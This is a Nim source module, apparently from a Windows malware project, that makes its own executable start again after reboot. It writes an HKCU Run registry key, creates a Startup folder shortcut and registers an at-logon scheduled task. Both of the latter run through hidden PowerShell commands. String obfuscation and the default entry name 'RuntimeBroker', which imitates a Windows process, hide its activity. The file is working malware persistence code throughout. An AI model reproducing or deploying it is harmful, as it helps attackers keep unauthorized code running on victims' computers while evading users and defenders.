import std/strutils

import ../global
import ../general/strings
import ../winapi/handlers
import ../winapi/utils

const
  runKeyPath = r"Software\Microsoft\Windows\CurrentVersion\Run"
  startupTail = r"\Microsoft\Windows\Start Menu\Programs\Startup"

type
  ProcessInformation = object
    hProcess, hThread: pointer
    dwProcessId, dwThreadId: uint32

  StartupInfoW = object
    cb: culong
    reserved: pointer
    desktop: pointer
    title: pointer
    x, y, xSize, ySize: culong
    xCountChars, yCountChars: culong
    fillAttribute: culong
    flags: culong
    showWindow: uint16
    cbReserved2: uint16
    lpReserved2: pointer
    hStdInput, hStdOutput, hStdError: pointer

proc currentExePath(): string =
  # Reads the full path of the running executable
  var w: array[1024, uint16]
  let n = getModuleFileNameW(nil, addr w[0], culong(w.len))
  if n == 0:
    return ""
  wideToAscii(addr w[0], culong(n * 2))

proc parentDir(path: string): string =
  # Returns the directory part of a Windows path
  let i = path.rfind('\\')
  if i > 0: path[0 ..< i] else: ""

proc envValue(name: string): string =
  # Reads an environment variable into a string
  var wname: array[128, uint16]
  var wval: array[512, uint16]
  asciiWide(name, wname)
  let n = getEnvironmentVariableW(addr wname[0], addr wval[0], culong(wval.len))
  if n == 0:
    return ""
  var buf: array[512, char]
  let l = wtoa(wval, buf)
  if l <= 0:
    return ""
  result = newString(l)
  copyMem(addr result[0], addr buf[0], l)

proc psQuote(raw: string): string =
  # Quotes a value for a single quoted PowerShell literal
  "'" & raw.replace("'", "''") & "'"

proc runHidden(cmdLine: string): bool =
  # Starts a command line without creating a console window
  if cmdLine.len == 0 or cmdLine.len >= 4096:
    return false
  var wcmd: array[4096, uint16]
  asciiWide(cmdLine, wcmd)
  var si: StartupInfoW
  zeroMem(addr si, sizeof(si))
  si.cb = culong(sizeof(StartupInfoW))
  var pi: ProcessInformation
  zeroMem(addr pi, sizeof(pi))
  if createProcessW(nil, addr wcmd[0], nil, nil, 0, CREATE_NO_WINDOW, nil, nil,
      addr si, addr pi) == 0:
    return false
  discard closeHandle(pi.hThread)
  discard closeHandle(pi.hProcess)
  true

proc runPowerShell(script: string) =
  # Runs a PowerShell script silently
  let sysroot = envValue(obf("SYSTEMROOT"))
  let ps = if sysroot.len > 0:
      sysroot & obf("\\System32\\WindowsPowerShell\\v1.0\\powershell.exe")
    else:
      obf("powershell.exe")
  discard runHidden(ps & obf(" -NoProfile -NonInteractive -WindowStyle Hidden -Command ") & script)

proc installRunKey(exe, valueName: string): bool =
  # Writes the executable path into the HKCU Run key
  var wSub: array[512, uint16]
  var wName: array[256, uint16]
  var wVal: array[1024, uint16]
  if exe.len + 1 >= wVal.len or valueName.len + 1 >= wName.len:
    return false
  asciiWide(runKeyPath, wSub)
  asciiWide(valueName, wName)
  asciiWide(exe, wVal)
  var hKey: pointer = nil
  if regCreateKeyExW(hkeyCurrentUser, addr wSub[0], 0, nil, 0, keyWrite, nil,
      addr hKey, nil) != errorSuccess:
    return false
  let st = regSetValueExW(hKey, addr wName[0], 0, regSz, addr wVal[0],
      culong((exe.len + 1) * 2))
  discard regCloseKey(hKey)
  st == errorSuccess

proc installStartupLnk(exe, linkName: string) =
  # Creates a Startup folder shortcut pointing at the executable
  let appdata = envValue(obf("APPDATA"))
  if appdata.len == 0:
    return
  let lnk = appdata & startupTail & obf("\\") & linkName & obf(".lnk")
  var script = obf("$s=New-Object -ComObject WScript.Shell; ")
  script.add obf("$l=$s.CreateShortcut(") & psQuote(lnk) & obf("); ")
  script.add obf("$l.TargetPath=") & psQuote(exe) & obf("; ")
  script.add obf("$l.WorkingDirectory=") & psQuote(parentDir(exe)) & obf("; ")
  script.add obf("$l.WindowStyle=7; $l.Save()")
  runPowerShell(script)

proc installScheduledTask(exe, taskName: string) =
  # Registers an at-logon scheduled task for the current user
  var script = obf("$a=New-ScheduledTaskAction -Execute ") & psQuote(exe) & obf("; ")
  script.add obf("$t=New-ScheduledTaskTrigger -AtLogOn; ")
  script.add obf("Register-ScheduledTask -TaskName ") & psQuote(taskName) &
    obf(" -Action $a -Trigger $t -Force | Out-Null")
  runPowerShell(script)

proc applyPersistence*(): void =
  # Installs the configured persistence entry for this executable
  let mode = persistence
  if mode == obf("off") or mode.len == 0:
    return
  let exe = currentExePath()
  if exe.len == 0:
    return
  let name = if persistName.len > 0: persistName else: obf("RuntimeBroker")
  if mode == obf("runkey_hkcu") or mode == obf("all"):
    discard installRunKey(exe, name)
  if mode == obf("schtask_logon") or mode == obf("all"):
    installScheduledTask(exe, name)
  if mode == obf("startup_lnk") or mode == obf("all"):
    installStartupLnk(exe, name)
